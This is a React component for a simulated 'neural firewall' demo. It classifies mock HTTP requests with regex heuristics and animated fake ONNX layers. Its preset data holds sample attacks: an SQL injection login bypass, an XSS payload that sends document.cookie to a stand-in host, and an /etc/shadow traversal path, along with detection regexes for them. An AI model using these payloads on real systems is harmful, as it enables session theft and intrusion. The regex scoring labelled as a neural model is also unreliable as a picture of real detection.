/**
 * @license
 * SPDX-License-Identifier: Apache-2.0
 */

import { useState, useEffect } from "react";
import { motion, AnimatePresence } from "motion/react";
import { Shield, ShieldAlert, ShieldCheck, AlertTriangle, Play, HelpCircle, Terminal } from "lucide-react";
import { HttpPacket } from "../types";

const MOCK_PRESETS = [
  {
    id: "preset_normal",
    name: "Safe GET Query",
    method: "GET" as const,
    path: "/api/products?category=neural_chips&sort=desc",
    payload: "None",
    classification: "Normal" as const,
    threatScore: 1.2,
    mitreTechnique: "None (Approved traffic)",
    status: "PASSED" as const
  },
  {
    id: "preset_sqli",
    name: "SQL Injection Payload",
    method: "POST" as const,
    path: "/api/auth/gatekeeper",
    payload: `{"username": "admin' OR '1'='1' --", "client_sig": "hash_x92a"}`,
    classification: "SQL Injection" as const,
    threatScore: 99.4,
    mitreTechnique: "T1190 - Exploit Public-Facing Application",
    status: "BLOCKED" as const
  },
  {
    id: "preset_xss",
    name: "Cross-Site Scripting (XSS)",
    method: "POST" as const,
    path: "/api/portal/comments",
    payload: `{"user": "guest", "body": "<script>fetch('http://malicious-node.io/steal?c='+document.cookie)</script>"}`,
    classification: "XSS Payload" as const,
    threatScore: 97.8,
    mitreTechnique: "T1059 - Command and Scripting Interpreter",
    status: "BLOCKED" as const
  },
  {
    id: "preset_traversal",
    name: "Directory Traversal",
    method: "GET" as const,
    path: "/static/files/../../../../etc/shadow",
    payload: "None",
    classification: "Directory Traversal" as const,
    threatScore: 95.6,
    mitreTechnique: "T1083 - File and Directory Discovery",
    status: "BLOCKED" as const
  }
];

export default function NeuroWallSim() {
  const [activePresetId, setActivePresetId] = useState("preset_normal");
  const [customPath, setCustomPath] = useState("/api/query");
  const [customPayload, setCustomPayload] = useState("");
  const [customMethod, setCustomMethod] = useState<"GET" | "POST">("GET");
  
  const [isScanning, setIsScanning] = useState(false);
  const [scanProgress, setScanProgress] = useState(0);
  const [currentPacket, setCurrentPacket] = useState<HttpPacket | null>(null);
  const [packetHistory, setPacketHistory] = useState<HttpPacket[]>([]);

  // ONNX neural model activation states during sweep
  const [onnxActiveLayer, setOnnxActiveLayer] = useState<number>(-1);

  // Default setup
  useEffect(() => {
    // Populate with first preset on load
    injectPreset(MOCK_PRESETS[0]);
  }, []);

  const injectPreset = (preset: typeof MOCK_PRESETS[0]) => {
    setCurrentPacket({
      id: Math.random().toString(),
      timestamp: new Date().toLocaleTimeString(),
      sourceIp: "192.168.42." + Math.floor(Math.random() * 254 + 1),
      method: preset.method,
      path: preset.path,
      payload: preset.payload,
      threatScore: preset.threatScore,
      classification: preset.classification,
      mitreTechnique: preset.mitreTechnique,
      status: preset.status
    });
  };

  // Run dynamic heuristics on custom inputs
  const evaluateCustomInput = (): HttpPacket => {
    const combinedInput = (customPath + " " + customPayload).toLowerCase();
    let score = 0.5;
    let classification: HttpPacket["classification"] = "Normal";
    let mitre = "None (Approved traffic)";
    let status: HttpPacket["status"] = "PASSED";

    // Regex check for SQLi
    if (
      /('|"|;|\/\*|\*\/|union|select|insert|update|delete|drop|where|or 1=1|--)/i.test(combinedInput)
    ) {
      score = Math.floor(Math.random() * 15) + 85; // 85-99%
      classification = "SQL Injection";
      mitre = "T1190 - Exploit Public-Facing Application";
      status = "BLOCKED";
    }
    // Regex check for XSS
    else if (
      /(<script|javascript:|onerror|onload|alert\(|<iframe|<img src)/i.test(combinedInput)
    ) {
      score = Math.floor(Math.random() * 15) + 82;
      classification = "XSS Payload";
      mitre = "T1059 - Command and Scripting Interpreter";
      status = "BLOCKED";
    }
    // Directory Traversal
    else if (/(\.\.\/|\.\.\\|etc\/passwd|etc\/shadow|win.ini)/i.test(combinedInput)) {
      score = Math.floor(Math.random() * 15) + 80;
      classification = "Directory Traversal";
      mitre = "T1083 - File and Directory Discovery";
      status = "BLOCKED";
    }
    // General anomaly if long or sketchy
    else if (customPayload.length > 300) {
      score = Math.floor(Math.random() * 25) + 60;
      classification = "Anomalous Behavior";
      mitre = "T1071 - Application Layer Protocol";
      status = "ALERT";
    }

    return {
      id: Math.random().toString(),
      timestamp: new Date().toLocaleTimeString(),
      sourceIp: "10.42.103." + Math.floor(Math.random() * 254 + 1),
      method: customMethod,
      path: customPath,
      payload: customPayload || "None",
      threatScore: Number(score.toFixed(1)),
      classification,
      mitreTechnique: mitre,
      status
    };
  };

  const triggerScan = () => {
    if (isScanning) return;
    setIsScanning(true);
    setScanProgress(0);
    setOnnxActiveLayer(0);

    let packet: HttpPacket;
    if (activePresetId === "custom") {
      packet = evaluateCustomInput();
    } else {
      const preset = MOCK_PRESETS.find(p => p.id === activePresetId)!;
      packet = {
        ...preset,
        id: Math.random().toString(),
        timestamp: new Date().toLocaleTimeString(),
        sourceIp: "192.168.12." + Math.floor(Math.random() * 254 + 1)
      };
    }
    
    setCurrentPacket(packet);

    // Progressive scanning intervals
    const interval = setInterval(() => {
      setScanProgress((prev) => {
        const next = prev + 5;
        
        // Cycle ONNX layers based on progress
        if (next < 20) setOnnxActiveLayer(0); // Input Layer
        else if (next < 40) setOnnxActiveLayer(1); // Conv1D
        else if (next < 60) setOnnxActiveLayer(2); // Bidirectional LSTM
        else if (next < 80) setOnnxActiveLayer(3); // Multi-head Attention
        else if (next < 95) setOnnxActiveLayer(4); // Sigmoid Output
        else setOnnxActiveLayer(5); // Complete

        if (next >= 100) {
          clearInterval(interval);
          setIsScanning(false);
          // Add to log history
          setPacketHistory((prevHistory) => [packet, ...prevHistory.slice(0, 9)]);
          return 100;
        }
        return next;
      });
    }, 100);
  };

  return (
    <div className="grid grid-cols-1 xl:grid-cols-12 gap-6" id="neuro-wall-root">
      {/* Left Column: Preset & Injector Panel */}
      <div className="xl:col-span-5 flex flex-col gap-6" id="neuro-injector">
        <div className="p-5 bg-slate-950/75 border border-cyan-500/15 rounded-lg overflow-hidden relative">
          <div className="absolute inset-0 bg-gradient-to-b from-cyan-500/5 to-transparent pointer-events-none" />
          <h3 className="font-display font-bold text-white text-lg mb-2 flex items-center gap-2">
            <Shield className="text-cyan-400 w-5 h-5" />
            Neuro Wall HTTP Injector
          </h3>
          <p className="text-xs text-slate-400 mb-5 leading-relaxed">
            Inject structured packets into the pipeline. Watch our neural analyzer parse string configurations and apply real-time safety matrices.
          </p>

          {/* Quick Presets */}
          <div className="mb-5">
            <span className="font-mono text-[10px] text-cyan-400 font-semibold tracking-wider block mb-2.5">// TRAFFIC PRESETS</span>
            <div className="grid grid-cols-2 gap-2">
              {MOCK_PRESETS.map((p) => (
                <button
                  key={p.id}
                  onClick={() => {
                    if (!isScanning) {
                      setActivePresetId(p.id);
                      injectPreset(p);
                    }
                  }}
                  disabled={isScanning}
                  className={`p-2.5 rounded text-left border text-xs transition-all ${
                    activePresetId === p.id
                      ? "bg-cyan-500/10 border-cyan-500/40 text-white"
                      : "bg-slate-900/40 border-slate-800 hover:border-cyan-500/20 text-slate-400"
                  } disabled:opacity-50 cursor-pointer`}
                >
                  <div className="font-semibold truncate">{p.name}</div>
                  <div className="font-mono text-[9px] text-slate-500 mt-1">{p.method} {p.path.substring(0, 15)}...</div>
                </button>
              ))}
              <button
                onClick={() => {
                  if (!isScanning) {
                    setActivePresetId("custom");
                  }
                }}
                disabled={isScanning}
                className={`p-2.5 rounded text-left border text-xs transition-all col-span-2 ${
                  activePresetId === "custom"
                    ? "bg-cyan-500/10 border-cyan-500/40 text-white"
                    : "bg-slate-900/40 border-slate-800 hover:border-cyan-500/20 text-slate-400"
                } disabled:opacity-50 cursor-pointer`}
              >
                <div className="font-semibold">// CUSTOM INJECTOR TERMINAL</div>
                <p className="text-[10px] text-slate-500 mt-0.5">Author custom payloads and verify prediction robustness.</p>
              </button>
            </div>
          </div>

          {/* Custom Terminal Fields */}
          {activePresetId === "custom" && (
            <motion.div
              initial={{ height: 0, opacity: 0 }}
              animate={{ height: "auto", opacity: 1 }}
              className="space-y-3 mb-5 p-3 bg-slate-900/40 rounded border border-slate-800"
            >
              <div className="flex gap-2">
                <select
                  value={customMethod}
                  onChange={(e) => setCustomMethod(e.target.value as "GET" | "POST")}
                  disabled={isScanning}
                  className="bg-slate-950 border border-slate-800 text-slate-300 font-mono text-xs rounded px-2 py-1 outline-none focus:border-cyan-500/40"
                >
                  <option value="GET">GET</option>
                  <option value="POST">POST</option>
                </select>
                <input
                  type="text"
                  value={customPath}
                  onChange={(e) => setCustomPath(e.target.value)}
                  disabled={isScanning}
                  placeholder="/api/route"
                  className="flex-1 bg-slate-950 border border-slate-800 text-slate-300 font-mono text-xs rounded px-2.5 py-1 outline-none focus:border-cyan-500/40"
                />
              </div>
              {customMethod === "POST" && (
                <textarea
                  value={customPayload}
                  onChange={(e) => setCustomPayload(e.target.value)}
                  disabled={isScanning}
                  placeholder='{"key": "your_custom_payload_payload"}'
                  rows={3}
                  className="w-full bg-slate-950 border border-slate-800 text-slate-300 font-mono text-xs rounded p-2 outline-none focus:border-cyan-500/40 resize-none"
                />
              )}
            </motion.div>
          )}

          <button
            onClick={triggerScan}
            disabled={isScanning || !currentPacket}
            className="w-full py-2.5 px-4 bg-cyan-500/20 border border-cyan-500/40 hover:bg-cyan-500/40 text-cyan-300 rounded font-mono text-xs font-semibold flex items-center justify-center gap-2 transition-all cursor-pointer disabled:opacity-50"
          >
            <Play className="w-4 h-4" />
            ANALYZE TRAFFIC SEGMENT
          </button>
        </div>

        {/* ONNX Model Layer Schematic */}
        <div className="p-5 bg-slate-950/50 border border-slate-900 rounded-lg">
          <span className="font-mono text-[10px] text-slate-500 font-semibold tracking-wider block mb-4">// ONNX MODEL DEPLOYMENT ARTIFACTS</span>
          
          <div className="space-y-2.5 font-mono text-xs">
            <div className={`p-2.5 rounded border flex justify-between transition-colors ${onnxActiveLayer === 0 ? 'bg-cyan-500/10 border-cyan-500/40 text-cyan-300' : 'bg-slate-900/20 border-slate-900/60 text-slate-400'}`}>
              <span>Layer 0: Input Tokenization</span>
              <span>[1, 512]</span>
            </div>
            <div className={`p-2.5 rounded border flex justify-between transition-colors ${onnxActiveLayer === 1 ? 'bg-cyan-500/10 border-cyan-500/40 text-cyan-300' : 'bg-slate-900/20 border-slate-900/60 text-slate-400'}`}>
              <span>Layer 1: Temporal Conv1D</span>
              <span>[1, 128, 256]</span>
            </div>
            <div className={`p-2.5 rounded border flex justify-between transition-colors ${onnxActiveLayer === 2 ? 'bg-cyan-500/10 border-cyan-500/40 text-cyan-300' : 'bg-slate-900/20 border-slate-900/60 text-slate-400'}`}>
              <span>Layer 2: Bidirectional LSTM</span>
              <span>[1, 128, 128]</span>
            </div>
            <div className={`p-2.5 rounded border flex justify-between transition-colors ${onnxActiveLayer === 3 ? 'bg-cyan-500/10 border-cyan-500/40 text-cyan-300' : 'bg-slate-900/20 border-slate-900/60 text-slate-400'}`}>
              <span>Layer 3: Attention Focus</span>
              <span>[1, 128]</span>
            </div>
            <div className={`p-2.5 rounded border flex justify-between transition-colors ${onnxActiveLayer === 4 ? 'bg-cyan-500/10 border-cyan-500/40 text-cyan-300' : 'bg-slate-900/20 border-slate-900/60 text-slate-400'}`}>
              <span>Layer 4: Output Logit (Sigmoid)</span>
              <span>[0.0, 1.0]</span>
            </div>
          </div>
        </div>
      </div>

      {/* Right Column: Live Analyzer Visualization */}
      <div className="xl:col-span-7 flex flex-col gap-6" id="neuro-analyzer-display">
        {/* Active Laser Sweeper Scanning Unit */}
        <div className="bg-slate-950/70 border border-slate-900 rounded-lg p-5 relative overflow-hidden flex flex-col" id="laser-sweeper-unit">
          <div className="absolute inset-0 cyber-grid-dense pointer-events-none opacity-20" />
          
          <div className="flex justify-between items-center mb-4">
            <span className="font-mono text-[10px] text-cyan-400 font-semibold tracking-wider flex items-center gap-1.5">
              <span className="w-1.5 h-1.5 rounded-full bg-cyan-400 animate-pulse" />
              NEURAL_TRAFFIC_AUDITOR_SCREEN
            </span>
            <span className="font-mono text-[10px] text-slate-500">PACKET_SIG_INLINE</span>
          </div>

          {/* Holographic scanning packet card */}
          {currentPacket && (
            <div className="relative p-5 bg-slate-950 border border-slate-800 rounded flex-1 flex flex-col justify-between overflow-hidden min-h-[220px]">
              
              {/* Laser Line Overlay during active scanning */}
              {isScanning && (
                <motion.div
                  className="absolute inset-x-0 h-0.5 bg-cyan-400 shadow-[0_0_10px_#06b6d4] z-10"
                  animate={{ top: ["0%", "100%", "0%"] }}
                  transition={{ repeat: Infinity, duration: 2, ease: "easeInOut" }}
                />
              )}

              {/* Laser grid glowing sweep mask */}
              {isScanning && (
                <div className="absolute inset-0 bg-cyan-500/5 pointer-events-none z-0" />
              )}

              <div className="relative z-10 space-y-3">
                <div className="flex justify-between items-center font-mono text-[11px] text-slate-400 border-b border-slate-900 pb-2">
                  <span>IP: {currentPacket.sourceIp}</span>
                  <span>{currentPacket.timestamp}</span>
                </div>

                <div className="font-mono text-sm">
                  <span className="text-cyan-400 font-bold mr-2">{currentPacket.method}</span>
                  <span className="text-slate-200">{currentPacket.path}</span>
                </div>

                <div className="bg-slate-900/60 p-3 rounded border border-slate-800/60">
                  <div className="font-mono text-[10px] text-slate-500 mb-1">// PAYLOAD_BUFFER</div>
                  <pre className="font-mono text-xs text-slate-300 truncate max-w-full overflow-hidden whitespace-pre-wrap leading-tight font-light">
                    {currentPacket.payload}
                  </pre>
                </div>
              </div>

              {/* Status footer inside card */}
              <div className="relative z-10 flex justify-between items-end border-t border-slate-900 pt-3 mt-4">
                <div>
                  <div className="text-[10px] font-mono text-slate-500 mb-0.5">// THREAT_SCORE</div>
                  <div className="flex items-baseline gap-1">
                    <span className={`text-2xl font-bold font-mono ${
                      isScanning 
                        ? "text-slate-400" 
                        : currentPacket.threatScore > 50 
                        ? "text-red-500 glow-red" 
                        : "text-emerald-400"
                    }`}>
                      {isScanning ? `${Math.floor(scanProgress)}%` : `${currentPacket.threatScore}%`}
                    </span>
                    <span className="text-[10px] text-slate-500">RISK_LIMIT</span>
                  </div>
                </div>

                <div className="text-right">
                  {isScanning ? (
                    <div className="text-cyan-400 font-mono text-xs animate-pulse font-semibold">
                      SCANNING_IN_PROGRESS...
                    </div>
                  ) : (
                    <div className="flex flex-col items-end">
                      <div className="text-[10px] font-mono text-slate-500 mb-0.5">// DISPOSITION</div>
                      <span className={`inline-flex items-center gap-1 px-2.5 py-1 rounded text-xs font-semibold font-mono ${
                        currentPacket.status === "BLOCKED"
                          ? "bg-red-500/10 border border-red-500/30 text-red-400"
                          : currentPacket.status === "ALERT"
                          ? "bg-amber-500/10 border border-amber-500/30 text-amber-400"
                          : "bg-emerald-500/10 border border-emerald-500/30 text-emerald-400"
                      }`}>
                        {currentPacket.status === "BLOCKED" ? (
                          <>
                            <ShieldAlert className="w-3.5 h-3.5" />
                            BLOCKED & ISOLATED
                          </>
                        ) : currentPacket.status === "ALERT" ? (
                          <>
                            <AlertTriangle className="w-3.5 h-3.5" />
                            ALERT PROMPTED
                          </>
                        ) : (
                          <>
                            <ShieldCheck className="w-3.5 h-3.5" />
                            PASSED
                          </>
                        )}
                      </span>
                    </div>
                  )}
                </div>
              </div>
            </div>
          )}

          {/* Classification Metadata Detail Card */}
          <AnimatePresence mode="wait">
            {!isScanning && currentPacket && (
              <motion.div
                initial={{ opacity: 0, y: 10 }}
                animate={{ opacity: 1, y: 0 }}
                exit={{ opacity: 0 }}
                className="mt-4 p-4 bg-slate-900/30 border border-slate-900 rounded"
              >
                <div className="grid grid-cols-2 gap-4 text-xs font-mono">
                  <div>
                    <span className="text-slate-500 text-[10px] block">// MALWARE_CLASS</span>
                    <span className="font-semibold text-slate-200 mt-0.5 block">{currentPacket.classification}</span>
                  </div>
                  <div>
                    <span className="text-slate-500 text-[10px] block">// MITRE_MAP</span>
                    <span className="font-semibold text-cyan-400 mt-0.5 block">{currentPacket.mitreTechnique}</span>
                  </div>
                </div>
              </motion.div>
            )}
          </AnimatePresence>
        </div>

        {/* Audit Log Stream */}
        <div className="bg-slate-950 border border-slate-900 rounded-lg flex-1 flex flex-col h-[180px] overflow-hidden">
          <div className="bg-slate-900/80 px-4 py-2 border-b border-slate-900 flex justify-between items-center">
            <span className="font-mono text-xs text-slate-400 flex items-center gap-2">
              <Terminal className="w-3.5 h-3.5 text-cyan-400" />
              FIREWALL_HISTORIC_AUDIT_LOGS
            </span>
            <span className="font-mono text-[10px] text-slate-500">TRAFFIC: INGESTED</span>
          </div>
          <div className="p-4 flex-1 overflow-y-auto font-mono text-xs space-y-1.5 scrollbar">
            {packetHistory.length === 0 ? (
              <div className="text-slate-600 text-center py-6 italic">
                Awaiting traffic segment evaluations... Log stream currently stagnant.
              </div>
            ) : (
              packetHistory.map((packet, idx) => (
                <div key={idx} className="flex justify-between items-center border-b border-slate-900/50 pb-1.5">
                  <div className="flex gap-2 items-center">
                    <span className="text-slate-500 text-[10px]">[{packet.timestamp}]</span>
                    <span className={`text-[10px] ${packet.status === 'BLOCKED' ? 'text-red-400' : 'text-emerald-400'}`}>[{packet.status}]</span>
                    <span className="text-slate-300 font-semibold">{packet.method}</span>
                    <span className="text-slate-400 truncate max-w-[200px]">{packet.path}</span>
                  </div>
                  <div className="flex gap-3 items-center">
                    <span className="text-slate-500 text-[10px]">Score: {packet.threatScore}%</span>
                    <span className="text-cyan-400 text-[10px]">{packet.classification}</span>
                  </div>
                </div>
              ))
            )}
          </div>
        </div>
      </div>
    </div>
  );
}
